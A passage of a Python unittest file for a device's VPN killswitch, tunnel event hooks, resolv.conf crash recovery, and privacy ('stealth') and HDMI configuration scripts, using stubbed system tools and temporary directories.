        nft_kill = (self.run_dir / "nftables.conf").read_text(encoding="utf-8")
        out_kill = chain_rules(nft_kill, "output_guard")
        self.assertTrue(any('oifname { "lo", "usb0" } accept' in r for r in out_kill))
        self.assertTrue(any("dport { 53, 853 } drop" in r for r in out_kill))
        self.assertTrue(any('oifname { "wlan*", "wlx*", "lan*", "eth*", "en*", "ppp*", "wwan*" } drop' in r for r in out_kill))

        # Boundary E: If /run fills up AFTER portal-grace was cleanly entered, expiration still re-locks strict tunnel!
        self.assertEqual(self.run_cli("up", "--scene", "shield", "--profile", "enospc-wg", extra_env=base_env).returncode, 0)
        self.assertEqual(self.run_cli("portal-grace", "--seconds", "60", extra_env=base_env).returncode, 0)
        self.assertEqual(self.run_cli("status", "--badge", extra_env=base_env).stdout.strip(), "PORTAL")
        st_pg = json.loads((self.run_dir / "state.json").read_text(encoding="utf-8"))
        st_pg["portal_grace_until"] = int(time.time()) - 2
        self.replace_state(st_pg)

        r_exp = self.run_cli(
            "_portal-grace-watch",
            extra_env={**base_env, "CZ_TUNNEL_FAKE_ENOSPC_AFTER": "0"},
        )
        self.assertEqual(r_exp.returncode, 0, r_exp.stderr)
        w_deadline = time.monotonic() + 1.5
        while (self.run_dir / ".fake-portal-watcher.pid").exists() and time.monotonic() < w_deadline:
            time.sleep(0.05)
        assert_strict_up_intact("expire-under-enospc")
        self.run_cli("down", extra_env=base_env)

        # Boundary F: `nft` reads the rules from its standard input when nftables.conf cannot be made at all
        self.assertEqual(self.run_cli("up", "--scene", "shield", "--profile", "enospc-wg", extra_env=base_env).returncode, 0)
        (self.run_dir / "nftables.conf").unlink()
        (self.run_dir / "nftables.conf").mkdir()
        held = self.run_cli("down", "--keep-killswitch", extra_env={**base_env, "CZ_TUNNEL_FAKE_ENOSPC_AFTER": "0"})
        self.assertEqual(held.returncode, 0, held.stderr)
        self.assertEqual(self._read_net_ops()[-1], ["/usr/sbin/nft", "-f", "-"])
        loaded = json.loads(net_state_file.read_text(encoding="utf-8"))
        self.assertTrue(loaded["nft_stdin_only"])
        rules = chain_rules(loaded["nft_table"], "output_guard")
        self.assertIn("meta l4proto { tcp, udp } th dport { 53, 853 } drop", rules)
        self.assertIn('oifname { "wlan*", "wlx*", "lan*", "eth*", "en*", "ppp*", "wwan*" } drop', rules)
        self.assertEqual(self.run_cli("status", "--badge", extra_env=base_env).stdout.strip(), "KILL")

    def test_tunnel_event_hooks_and_low_battery_edge_triggers(self) -> None:
        hooks_dir = self.base / "hooks.d"
        hooks_dir.mkdir(parents=True, exist_ok=True)
        marker_dir = self.base / "hook-markers"
        marker_dir.mkdir(parents=True, exist_ok=True)
        power_dir = self.base / "power_supply"
        bat0 = power_dir / "BAT0"
        bat0.mkdir(parents=True, exist_ok=True)
        (bat0 / "type").write_text("Battery\n", encoding="utf-8")
        (bat0 / "status").write_text("Discharging\n", encoding="utf-8")
        (bat0 / "capacity").write_text("18\n", encoding="utf-8")

        log_file = self.base / "hook-events.log"
        good_hook = hooks_dir / "10-record"
        good_hook.write_text(
            f"#!/bin/sh\nprintf '%s|%s|%s\\n' \"$CZ_TUNNEL_EVENT\" \"$CZ_TUNNEL_SCENE\" \"$CZ_TUNNEL_IFACE\" >> {log_file}\n",
            encoding="utf-8",
        )
        good_hook.chmod(0o755)

        for ignored_name, mode in ((".hidden", 0o755), ("20-skip.bak", 0o755), ("20-pkg.dpkg-old", 0o755), ("30-noexec", 0o644)):
            p = hooks_dir / ignored_name
            p.write_text(f"#!/bin/sh\necho BAD >> {log_file}\n", encoding="utf-8")
            p.chmod(mode)

        hook_env = self.env(
            {
                "CZ_TUNNEL_HOOKS_DIR": str(hooks_dir),
                "CZ_TUNNEL_HOOK_STATE_DIR": str(marker_dir),
                "CZ_TUNNEL_SYS_POWER": str(power_dir),
            }
        )
        self.import_wg("wg", env=hook_env)
        up = self.run_cli("up", "--scene", "shield", "--profile", "wg", "--storage", "ephemeral", extra_env=hook_env)
        self.assertEqual(up.returncode, 0, up.stderr)
        self.assertEqual(self.run_cli("down", extra_env=hook_env).returncode, 0)
        self.assertEqual(log_file.read_text(encoding="utf-8").splitlines(), ["up|shield|wg0", "down|shield|wg0"])

        # `czctl` calls `_reconcile` when the battery gets low, and again when it recovers.
        log_file.unlink()
        marker = marker_dir / "cz-tunnel-low-batt"
        self.replace_state({"active": True, "status": "up", "scene": "dropbox", "tun_iface": "wg0", "switches": {}})

        def low_batt_events() -> list[str]:
            res = self.run_cli("_reconcile", extra_env=hook_env)
            self.assertEqual(res.returncode, 0, res.stderr)
            lines = log_file.read_text(encoding="utf-8").splitlines() if log_file.exists() else []
            return [ln for ln in lines if ln.startswith("low_batt")]

        self.assertEqual(low_batt_events(), ["low_batt|dropbox|wg0"])
        self.assertTrue(marker.is_file())
        self.assertEqual(len(low_batt_events()), 1, "once for each low battery")
        (bat0 / "status").write_text("Charging\n", encoding="utf-8")
        self.assertEqual(len(low_batt_events()), 1)
        self.assertFalse(marker.exists())
        (bat0 / "status").write_text("Discharging\n", encoding="utf-8")
        self.assertEqual(len(low_batt_events()), 2)

    def test_persistent_resolv_backup_power_cut_crash_recovery_and_active_guard(self) -> None:
        etc_sub = self.base / "sim-etc"
        etc_sub.mkdir()
        fake_resolv = etc_sub / "resolv.conf"
        extra = {"CZ_TUNNEL_RESOLV_CONF": str(fake_resolv)}

        self.assertEqual(
            self.run_cli(
                "import",
                "--from",
                "stdin",
                "--name",
                "crash-wg",
                "--storage",
                "persistent",
                stdin_text=self._sample_wg_conf(),
                extra_env=extra,
            ).returncode,
            0,
        )

        os.symlink("../run/NetworkManager/resolv.conf", fake_resolv)
        self.assertEqual(
            self.run_cli("up", "--scene", "shield", "--profile", "crash-wg", extra_env=extra).returncode,
            0,
        )
        self.assertFalse(os.path.islink(fake_resolv))
        self.assertIn("nameserver 1.1.1.1", fake_resolv.read_text(encoding="utf-8"))
        self.assertEqual(stat.S_IMODE(self.var_lib_dir.stat().st_mode), 0o700)
        self.assertTrue((self.var_lib_dir / "resolv.conf.meta.json").is_file())
        self.assertFalse((self.run_dir / "resolv.conf.meta.json").exists())

        self.assertEqual(self.run_cli("_reconcile", extra_env=extra).returncode, 0)
        self.assertEqual(self.run_cli("status", "--badge", extra_env=extra).stdout.strip(), "WG")
        self.assertFalse(os.path.islink(fake_resolv))
        self.assertIn("nameserver 1.1.1.1", fake_resolv.read_text(encoding="utf-8"))
        self.assertTrue((self.var_lib_dir / "resolv.conf.meta.json").is_file())

        shutil.rmtree(self.run_dir)
        self.assertFalse(self.run_dir.exists())
        self.assertTrue((self.var_lib_dir / "resolv.conf.meta.json").is_file())

        self.assertEqual(self.run_cli("_reconcile", extra_env=extra).returncode, 0)
        self.assertTrue(os.path.islink(fake_resolv))
        self.assertEqual(os.readlink(fake_resolv), "../run/NetworkManager/resolv.conf")
        self.assertFalse((self.var_lib_dir / "resolv.conf.meta.json").exists())
        self.assertFalse((self.var_lib_dir / "resolv.conf.bak").exists())

        self.assertEqual(self.run_cli("_reconcile", extra_env=extra).returncode, 0)
        self.assertTrue(os.path.islink(fake_resolv))
        self.assertEqual(os.readlink(fake_resolv), "../run/NetworkManager/resolv.conf")

        fake_resolv.unlink()
        orig_resolv_body = "# Custom static resolver\nnameserver 10.42.0.53\noptions edns0\n"
        fake_resolv.write_text(orig_resolv_body, encoding="utf-8")
        fake_resolv.chmod(0o640)

        self.assertEqual(
            self.run_cli("up", "--scene", "shield", "--profile", "crash-wg", extra_env=extra).returncode,
            0,
        )
        self.assertIn("nameserver 1.1.1.1", fake_resolv.read_text(encoding="utf-8"))
        self.assertTrue((self.var_lib_dir / "resolv.conf.meta.json").is_file())
        self.assertTrue((self.var_lib_dir / "resolv.conf.bak").is_file())

        shutil.rmtree(self.run_dir)
        self.assertEqual(self.run_cli("status", extra_env=extra).returncode, 0)
        self.assertFalse(os.path.islink(fake_resolv))
        self.assertEqual(fake_resolv.read_text(encoding="utf-8"), orig_resolv_body)
        self.assertEqual(stat.S_IMODE(fake_resolv.lstat().st_mode), 0o640)
        self.assertFalse((self.var_lib_dir / "resolv.conf.meta.json").exists())
        self.assertFalse((self.var_lib_dir / "resolv.conf.bak").exists())

        self.assertEqual(
            self.run_cli("up", "--scene", "shield", "--profile", "crash-wg", extra_env=extra).returncode,
            0,
        )
        shutil.move(str(self.var_lib_dir / "resolv.conf.meta.json"), str(self.run_dir / "resolv.conf.meta.json"))
        shutil.move(str(self.var_lib_dir / "resolv.conf.bak"), str(self.run_dir / "resolv.conf.bak"))
        self.assertEqual(self.run_cli("down", extra_env=extra).returncode, 0)
        self.assertEqual(fake_resolv.read_text(encoding="utf-8"), orig_resolv_body)
        self.assertEqual(stat.S_IMODE(fake_resolv.lstat().st_mode), 0o640)
        self.assertFalse((self.run_dir / "resolv.conf.meta.json").exists())
        self.assertFalse((self.run_dir / "resolv.conf.bak").exists())


class VendorDropInAndStealthHotplugConfigTests(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name)
        self.calls = self.root / "calls.log"
        self.bin_dir = self.root / "bin"
        self.bin_dir.mkdir()
        fake_tool = '#!/bin/sh\necho "${0##*/} $*" >> "$CALLS"\ncase "$*" in *" -C "*|"-C "*) exit 1 ;; esac\n'
        for name in ("iptables", "ip6tables", "nmcli", "sysctl", "systemctl", "sudo"):
            p = self.bin_dir / name
            p.write_text(fake_tool, encoding="utf-8")
            p.chmod(0o755)
        self.stealth_env = {
            "PATH": f"{self.bin_dir}:/usr/bin:/bin",
            "CALLS": str(self.calls),
            "CZ_STEALTH_ROOT": str(self.root),
        }

    def run_stealth(self, *args: str) -> list[str]:
        self.calls.write_text("", encoding="utf-8")
        proc = subprocess.run(
            [str(REPO_ROOT / "scripts" / "cz-stealth"), *args],
            env=self.stealth_env,
            capture_output=True,
            text=True,
            check=False,
        )
        self.assertEqual(proc.returncode, 0, proc.stderr)
        return self.calls.read_text(encoding="utf-8").splitlines()

    def test_vendor_dropins_relocated_to_usr_lib_and_50_chromium(self) -> None:
        expected_present = [
            "overlays/rootfs/usr/lib/NetworkManager/conf.d/20-wifi-powersave.conf",
            "overlays/rootfs/usr/lib/NetworkManager/conf.d/25-cz-privacy.conf",
            "overlays/rootfs/usr/lib/sysctl.d/50-cz-network.conf",
            "overlays/rootfs/usr/lib/systemd/journald.conf.d/50-cz-volatile.conf",
            "overlays/rootfs/usr/lib/modules-load.d/cardputerzero.conf",
            "overlays/rootfs/etc/chromium.d/50-cz-lowram",
        ]
        expected_absent = [
            "overlays/rootfs/etc/NetworkManager/conf.d/20-wifi-powersave.conf",
            "overlays/rootfs/etc/NetworkManager/conf.d/25-cz-privacy.conf",
            "overlays/rootfs/etc/sysctl.d/50-cz-network.conf",
            "overlays/rootfs/etc/systemd/journald.conf.d/volatile.conf",
            "overlays/rootfs/etc/modules-load.d/cardputerzero.conf",
            "overlays/rootfs/etc/chromium.d/zz-cz-lowram",
        ]
        for rel in expected_present:
            self.assertTrue((REPO_ROOT / rel).is_file(), f"missing relocated vendor drop-in {rel}")
        for rel in expected_absent:
            self.assertFalse((REPO_ROOT / rel).exists(), f"old /etc vendor drop-in still present: {rel}")

    def test_cz_stealth_restores_use_tempaddr_baseline_and_does_not_rewrite_25_cz_privacy(self) -> None:
        nm_etc_dir = self.root / "etc/NetworkManager/conf.d"
        nm_privacy = nm_etc_dir / "25-cz-privacy.conf"

        calls_stealth = self.run_stealth("stealth")
        self.assertIn("sysctl -qw net.ipv6.conf.all.use_tempaddr=2", calls_stealth)
        self.assertIn("sysctl -qw net.ipv6.conf.default.use_tempaddr=2", calls_stealth)
        self.assertFalse(nm_privacy.exists(), "cz-stealth must not create /etc/NetworkManager/conf.d/25-cz-privacy.conf")

        calls_off_default = self.run_stealth("off")
        self.assertIn("sysctl -qw net.ipv6.conf.all.use_tempaddr=0", calls_off_default)
        self.assertIn("sysctl -qw net.ipv6.conf.default.use_tempaddr=0", calls_off_default)
        self.assertFalse(nm_privacy.exists())

        usr_sysctl = self.root / "usr/lib/sysctl.d"
        etc_sysctl = self.root / "etc/sysctl.d"
        usr_sysctl.mkdir(parents=True, exist_ok=True)
        etc_sysctl.mkdir(parents=True, exist_ok=True)
        (usr_sysctl / "50-vendor.conf").write_text(
            "net.ipv6.conf.all.use_tempaddr = 2\nnet.ipv6.conf.default.use_tempaddr = 2\n",
            encoding="utf-8",
        )
        (etc_sysctl / "90-local.conf").write_text(
            "# Local admin preference\nnet.ipv6.conf.all.use_tempaddr = 1\nnet/ipv6/conf/default/use_tempaddr = 1\n",
            encoding="utf-8",
        )
        calls_off_override = self.run_stealth("off")
        self.assertIn("sysctl -qw net.ipv6.conf.all.use_tempaddr=1", calls_off_override)
        self.assertIn("sysctl -qw net.ipv6.conf.default.use_tempaddr=1", calls_off_override)

        (etc_sysctl / "90-local.conf").unlink()
        (etc_sysctl / "90-local.conf").symlink_to("/dev/null")
        (self.root / "etc/sysctl.conf").write_text("net.ipv6.conf.default.use_tempaddr=0\n", encoding="utf-8")
        calls_off_masked = self.run_stealth("off")
        self.assertIn("sysctl -qw net.ipv6.conf.all.use_tempaddr=2", calls_off_masked)
        self.assertIn("sysctl -qw net.ipv6.conf.default.use_tempaddr=0", calls_off_masked)

        nm_etc_dir.mkdir(parents=True, exist_ok=True)
        stock_bytes = (REPO_ROOT / "overlays/rootfs/usr/lib/NetworkManager/conf.d/25-cz-privacy.conf").read_bytes()
        nm_privacy.write_bytes(stock_bytes)
        user_override = nm_etc_dir / "90-user.conf"
        user_override.write_text("[connection]\nipv4.dhcp-send-hostname=1\n", encoding="utf-8")
        self.run_stealth("apply")
        self.assertFalse(nm_privacy.exists(), "unmodified stock v0.13.0 duplicate in /etc should be removed")
        self.assertEqual(user_override.read_text(encoding="utf-8"), "[connection]\nipv4.dhcp-send-hostname=1\n")

        custom_privacy = "# User customized\n[device]\nwifi.scan-rand-mac-address=no\n"
        nm_privacy.write_text(custom_privacy, encoding="utf-8")
        self.run_stealth("stealth")
        self.run_stealth("off")
        self.assertEqual(nm_privacy.read_text(encoding="utf-8"), custom_privacy)

    def test_comment_preserving_cz_stealth_and_cz_hdmi_desktop_writers(self) -> None:
        stealth_conf = self.root / "etc/default/cz-stealth"
        stealth_conf.parent.mkdir(parents=True, exist_ok=True)
        stealth_conf.write_text(
            "# Operator header note\n"
            "\n"
            "CUSTOM_VAR=1\n"
            "STEALTH_MODE=off\n"
            "# Keep this middle comment\n"
            "PASSIVE_MODE=off\n"
            'EXTRA_TAG="field-kit"\n'
            "\n"
            "# Trailing comment\n",
            encoding="utf-8",
        )
        stealth_conf.chmod(0o644)

        self.run_stealth("passive")
        self.assertEqual(
            stealth_conf.read_text(encoding="utf-8"),
            "# Operator header note\n"
            "\n"
            "CUSTOM_VAR=1\n"
            "STEALTH_MODE=on\n"
            "# Keep this middle comment\n"
            "PASSIVE_MODE=on\n"
            'EXTRA_TAG="field-kit"\n'
            "\n"
            "# Trailing comment\n",
        )
        self.assertEqual(stat.S_IMODE(stealth_conf.stat().st_mode), 0o644)

        self.run_stealth("off")
        self.assertIn("# Operator header note\n\nCUSTOM_VAR=1\nSTEALTH_MODE=off\n", stealth_conf.read_text(encoding="utf-8"))
        self.assertIn("# Keep this middle comment\nPASSIVE_MODE=off\n", stealth_conf.read_text(encoding="utf-8"))
        self.assertIn('EXTRA_TAG="field-kit"\n\n# Trailing comment\n', stealth_conf.read_text(encoding="utf-8"))
        self.assertEqual([p.name for p in stealth_conf.parent.iterdir()], ["cz-stealth"])

        hdmi_helper = (REPO_ROOT / "scripts" / "cz-hdmi-hotplug").read_text(encoding="utf-8")
        functions, found, _ = hdmi_helper.partition('\ncmd="${1:-status}"')
        self.assertTrue(found)

        hdmi_conf = self.root / "etc/default/cz-hdmi-desktop"
        hdmi_conf.write_text(
            "# Desk monitor configuration\n"
            "\n"
            "CUSTOM_VAR=1\n"
            "HDMI_DESKTOP_MODE=auto\n"
            "# Custom debounce seconds\n"
            "HDMI_UNPLUG_DELAY=12\n"
            "\n"
            "# End of file\n",
            encoding="utf-8",
        )
        hdmi_conf.chmod(0o644)

        for target_mode in ("always", "off", "auto"):
            subprocess.run(
                ["bash", "-c", functions + f'\nwrite_mode "{target_mode}"\n'],
                env={**os.environ, "CZ_HDMI_CONF": str(hdmi_conf)},
                check=True,
            )
            self.assertEqual(
                hdmi_conf.read_text(encoding="utf-8"),
                "# Desk monitor configuration\n"
                "\n"
                "CUSTOM_VAR=1\n"
                f"HDMI_DESKTOP_MODE={target_mode}\n"
                "# Custom debounce seconds\n"
                "HDMI_UNPLUG_DELAY=12\n"
                "\n"
                "# End of file\n",
            )
            self.assertEqual(stat.S_IMODE(hdmi_conf.stat().st_mode), 0o644)
        self.assertEqual([p.name for p in hdmi_conf.parent.iterdir() if "hdmi" in p.name], ["cz-hdmi-desktop"])


if __name__ == "__main__":
    unittest.main()
